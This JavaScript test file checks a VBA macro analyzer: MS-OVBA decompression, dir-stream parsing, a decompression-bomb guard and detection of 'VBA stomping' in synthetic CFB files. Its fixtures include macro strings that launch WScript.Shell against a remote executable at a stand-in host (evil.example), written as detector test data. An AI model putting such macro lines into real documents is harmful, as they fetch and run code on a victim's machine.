'use strict';
// vba-project.test.js — MS-OVBA decompression, `dir` parsing, module source,
// and the stomping check, on VBA projects built here as real CFB files.

const { test } = require('node:test');
const assert = require('node:assert/strict');
const { loadModules } = require('../helpers/load-bundle.js');

const ctx = loadModules(
  ['src/constants.js', 'src/renderers/ole-cfb-parser.js', 'src/vba-project.js', 'src/vba-utils.js'],
  { expose: ['VbaProject', 'OleCfbParser', 'analyzeVba', 'vbaYaraBuffer', 'IOC'] },
);
const { VbaProject: V, analyzeVba, vbaYaraBuffer } = ctx;
const findings = () => ({ risk: 'low', autoExec: [], modules: [], externalRefs: [], interestingStrings: [] });
const stompIocs = f => f.externalRefs.filter(r => /VBA stomping/.test(r.url));

const hex = s => Uint8Array.from(s.trim().split(/\s+/).map(x => parseInt(x, 16)));
const latin1 = u => Buffer.from(u).toString('latin1');
const bytes = s => Uint8Array.from(Buffer.from(s, 'latin1'));
const cat = (...parts) => {
  const out = new Uint8Array(parts.reduce((n, p) => n + p.length, 0));
  let o = 0;
  for (const p of parts) { out.set(p, o); o += p.length; }
  return out;
};

// MS-OVBA CompressedContainer using only literal tokens (valid input for
// the decompressor; real files also use copy tokens, covered by the spec
// vectors below). A literal chunk is 9/8 of its input and the size field
// is 12 bits, so this only handles inputs up to 3640 bytes.
function compressLiteral(data) {
  assert.ok(data.length <= 3640, 'compressLiteral: input too long for one literal chunk');
  const chunks = [Uint8Array.of(0x01)];
  for (let off = 0; off < data.length || off === 0; off += 4096) {
    const part = data.subarray(off, Math.min(off + 4096, data.length));
    const body = [];
    for (let i = 0; i < part.length; i += 8) {
      body.push(0x00);
      for (let j = i; j < Math.min(i + 8, part.length); j++) body.push(part[j]);
    }
    const size = body.length + 2;
    const header = 0xB000 | ((size - 3) & 0x0FFF);
    chunks.push(Uint8Array.of(header & 0xFF, header >> 8), Uint8Array.from(body));
    if (!data.length) break;
  }
  return cat(...chunks);
}

function record(id, data) {
  const h = new Uint8Array(6);
  const dv = new DataView(h.buffer);
  dv.setUint16(0, id, true);
  dv.setUint32(2, data.length, true);
  return cat(h, data);
}
const u16 = n => Uint8Array.of(n & 0xFF, n >> 8);
const u32 = n => { const b = new Uint8Array(4); new DataView(b.buffer).setUint32(0, n, true); return b; };

function dirStream(codePage, modules) {
  const parts = [record(0x0003, u16(codePage))];
  for (const m of modules) {
    parts.push(record(0x0019, bytes(m.name)), record(0x001A, bytes(m.name)),
      record(0x0032, Buffer.from(m.name, 'utf16le')), record(0x0031, u32(m.pcode.length)), record(0x002B, new Uint8Array(0)));
  }
  parts.push(record(0x0010, new Uint8Array(0)));
  return compressLiteral(cat(...parts));
}

// Minimal CFB v3 writer: 512-byte sectors, mini-stream cutoff 0 so every
// stream lives in regular sectors. Root → storage "VBA" → streams.
function cfb(streams) {
  const SS = 512;
  const names = Object.keys(streams);
  const dataSectors = [];
  const starts = {};
  for (const n of names) {
    const d = streams[n];
    starts[n] = d.length ? dataSectors.length : 0xFFFFFFFE;
    for (let o = 0; o < d.length; o += SS) {
      const s = new Uint8Array(SS); s.set(d.subarray(o, o + SS)); dataSectors.push({ s, owner: n });
    }
  }
  const entries = 2 + names.length;
  const dirSectors = Math.ceil(entries * 128 / SS);
  const total = 1 + dirSectors + dataSectors.length;   // FAT + dir + data
  const fat = new Uint32Array(SS / 4).fill(0xFFFFFFFF);
  fat[0] = 0xFFFFFFFD;                                  // FAT sector itself
  for (let i = 0; i < dirSectors; i++) fat[1 + i] = i + 1 < dirSectors ? 2 + i : 0xFFFFFFFE;
  for (let i = 0; i < dataSectors.length; i++) {
    const next = dataSectors[i + 1];
    fat[1 + dirSectors + i] = next && next.owner === dataSectors[i].owner ? 1 + dirSectors + i + 1 : 0xFFFFFFFE;
  }
  for (const n of names) if (starts[n] !== 0xFFFFFFFE) starts[n] += 1 + dirSectors;
  const header = new Uint8Array(SS);
  const hv = new DataView(header.buffer);
  header.set([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]);
  hv.setUint16(0x18, 0x3E, true); hv.setUint16(0x1A, 3, true); hv.setUint16(0x1C, 0xFFFE, true);
  hv.setUint16(0x1E, 9, true); hv.setUint16(0x20, 6, true);
  hv.setUint32(0x2C, 1, true);          // FAT sectors
  hv.setUint32(0x30, 1, true);          // first directory sector
  hv.setUint32(0x38, 0, true);          // mini-stream cutoff
  hv.setUint32(0x3C, 0xFFFFFFFE, true); hv.setUint32(0x44, 0xFFFFFFFE, true);
  for (let i = 0; i < 109; i++) hv.setUint32(0x4C + i * 4, i === 0 ? 0 : 0xFFFFFFFF, true);
  const dir = new Uint8Array(dirSectors * SS);
  const ent = (i, name, type, child, rsib, start, size) => {
    const o = i * 128, dv = new DataView(dir.buffer);
    const nm = Buffer.from(name + '\0', 'utf16le');
    dir.set(nm, o); dv.setUint16(o + 64, nm.length, true);
    dir[o + 66] = type; dir[o + 67] = 1;
    dv.setUint32(o + 68, 0xFFFFFFFF, true); dv.setUint32(o + 72, rsib, true); dv.setUint32(o + 76, child, true);
    dv.setUint32(o + 116, start, true); dv.setUint32(o + 120, size, true);
  };
  ent(0, 'Root Entry', 5, 1, 0xFFFFFFFF, 0xFFFFFFFE, 0);
  ent(1, 'VBA', 1, 2, 0xFFFFFFFF, 0, 0);
  names.forEach((n, k) => ent(2 + k, n, 2, 0xFFFFFFFF, k + 1 < names.length ? 3 + k : 0xFFFFFFFF, starts[n], streams[n].length));
  return cat(header, new Uint8Array(fat.buffer), dir, ...dataSectors.map(d => d.s));
}

// A project whose modules are { name, pcode (bytes), source (text) }.
function project(modules, codePage = 1252) {
  const streams = { dir: dirStream(codePage, modules) };
  for (const m of modules) streams[m.name] = cat(m.pcode, compressLiteral(bytes(m.source)));
  return cfb(streams);
}
const pcode = (...strings) => cat(new Uint8Array(64).fill(0xCC), ...strings.map(s => cat(bytes(s), Uint8Array.of(0, 0))), new Uint8Array(32));

test('decompress: MS-OVBA §3.2 examples', () => {
  assert.equal(latin1(V.decompress(hex('01 19 B0 00 61 62 63 64 65 66 67 68 00 69 6A 6B 6C 6D 6E 6F 70 00 71 72 73 74 75 76 2E'), 0)),
    'abcdefghijklmnopqrstuv.');
  assert.equal(latin1(V.decompress(hex('01 2F B0 00 23 61 61 61 62 63 64 65 82 66 00 70 61 67 68 69 6A 01 38 08 61 6B 6C 00 30 6D 6E 6F 70 06 71 02 70 04 10 72 73 74 75 76 10 77 78 79 7A 00 3C'), 0)),
    '#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa');
  assert.equal(latin1(V.decompress(hex('01 03 B0 02 61 45 00'), 0)), 'a'.repeat(73));
  assert.equal(V.decompress(hex('00 01 02'), 0), null, 'no signature byte');
});

test('reads module names, source, and p-code size from a real CFB', () => {
  const src = 'Attribute VB_Name = "Module1"\r\nSub AutoOpen()\r\n  MsgBox "hi"\r\nEnd Sub\r\n';
  const bin = project([
    { name: 'ThisDocument', pcode: pcode(), source: 'Attribute VB_Name = "ThisDocument"\r\n' },
    { name: 'Module1', pcode: pcode('MsgBox'), source: src },
  ]);
  const p = V.analyze(bin);
  assert.ok(p);
  assert.equal(p.codePage, 1252);
  assert.deepEqual(Array.from(p.modules, m => m.name), ['ThisDocument', 'Module1']);
  assert.equal(p.modules[1].source, src);
  assert.equal(p.modules[1].hasCode, true);
  assert.equal(p.modules[0].hasCode, false);
  assert.ok(p.modules[1].pcodeSize > 64);
  assert.equal(p.stomped, false);

  const f = findings();
  analyzeVba(f, bin);
  assert.deepEqual(Array.from(f.modules, m => m.name), ['ThisDocument', 'Module1']);
  assert.equal(f.autoExec.length, 1);
  assert.equal(f.risk, 'high', 'AutoOpen escalates');
  assert.equal(stompIocs(f).length, 0);
});

test('vbaYaraBuffer: raw bytes first, then the decompressed source', () => {
  const raw = Uint8Array.of(0xD0, 0xCF, 0x11, 0xE0);
  const out = new Uint8Array(vbaYaraBuffer(raw.buffer, [{ source: 'Sub A()' }, { source: '' }, { source: 'Shell "x"' }]));
  assert.deepEqual(Array.from(out.subarray(0, 4)), Array.from(raw));
  assert.equal(Buffer.from(out.subarray(4)).toString('utf8'), '\r\nSub A()\r\nShell "x"');
  assert.equal(vbaYaraBuffer(raw, [{ source: '' }]), null);
});

test('stomped module: suspicious p-code strings with no matching source', () => {
  const bin = project([
    { name: 'Module1', pcode: pcode('WScript.Shell', 'http://evil.example/p.exe'), source: 'Attribute VB_Name = "Module1"\r\n' },
  ]);
  const f = findings();
  analyzeVba(f, bin);
  const iocs = stompIocs(f);
  assert.equal(iocs.length, 1);
  assert.match(iocs[0].url, /Module1/);
  assert.equal(iocs[0].type, ctx.IOC.PATTERN);
  assert.equal(f.risk, 'critical');
});

test('intact module with the same strings in its source is not stomped', () => {
  const src = 'Attribute VB_Name = "Module1"\r\nSub X()\r\n  CreateObject("WScript.Shell").Run "http://evil.example/p.exe"\r\nEnd Sub\r\n';
  const bin = project([{ name: 'Module1', pcode: pcode('WScript.Shell', 'http://evil.example/p.exe'), source: src }]);
  assert.equal(V.analyze(bin).stomped, false);
});

test('an empty module with plain p-code is not stomped (old false positive)', () => {
  // A literal scan for `Attribute VB_` in the raw bytes calls this stomped,
  // because the source on disk is compressed.
  const bin = project([{ name: 'Sheet1', pcode: new Uint8Array(4000).fill(0x11), source: 'Attribute VB_Name = "Sheet1"\r\n' }]);
  const p = V.analyze(bin);
  assert.equal(p.stomped, false);
  assert.ok(p.modules[0].pcodeSize >= 4000);
});

test('not a VBA project: nothing detected, text fallback for modules', () => {
  assert.equal(V.analyze(new Uint8Array(0)), null);
  const f0 = findings();
  assert.equal(analyzeVba(f0, null), null);
  assert.equal(f0.modules.length, 0);
  const loose = bytes('Attribute VB_Name = "M"\r\nSub Hi()\r\n  MsgBox "Hello from a loose source dump"\r\nEnd Sub\r\n');
  const f = findings();
  assert.equal(analyzeVba(f, loose), null);
  assert.equal(f.modules[0].name, 'M');
  assert.equal(stompIocs(f).length, 0);
});

test('decompress stops at the output limit (bomb guard)', () => {
  // MS-OVBA vector: 7 bytes in, 73 out (one literal, one long copy).
  const vec = hex('01 03 B0 02 61 45 00');
  assert.equal(V.decompress(vec, 0).length, 73);
  assert.ok(V.decompress(vec, 0, 10).length <= 10);
  assert.ok(V.MAX_OUTPUT >= 1024 * 1024);
});
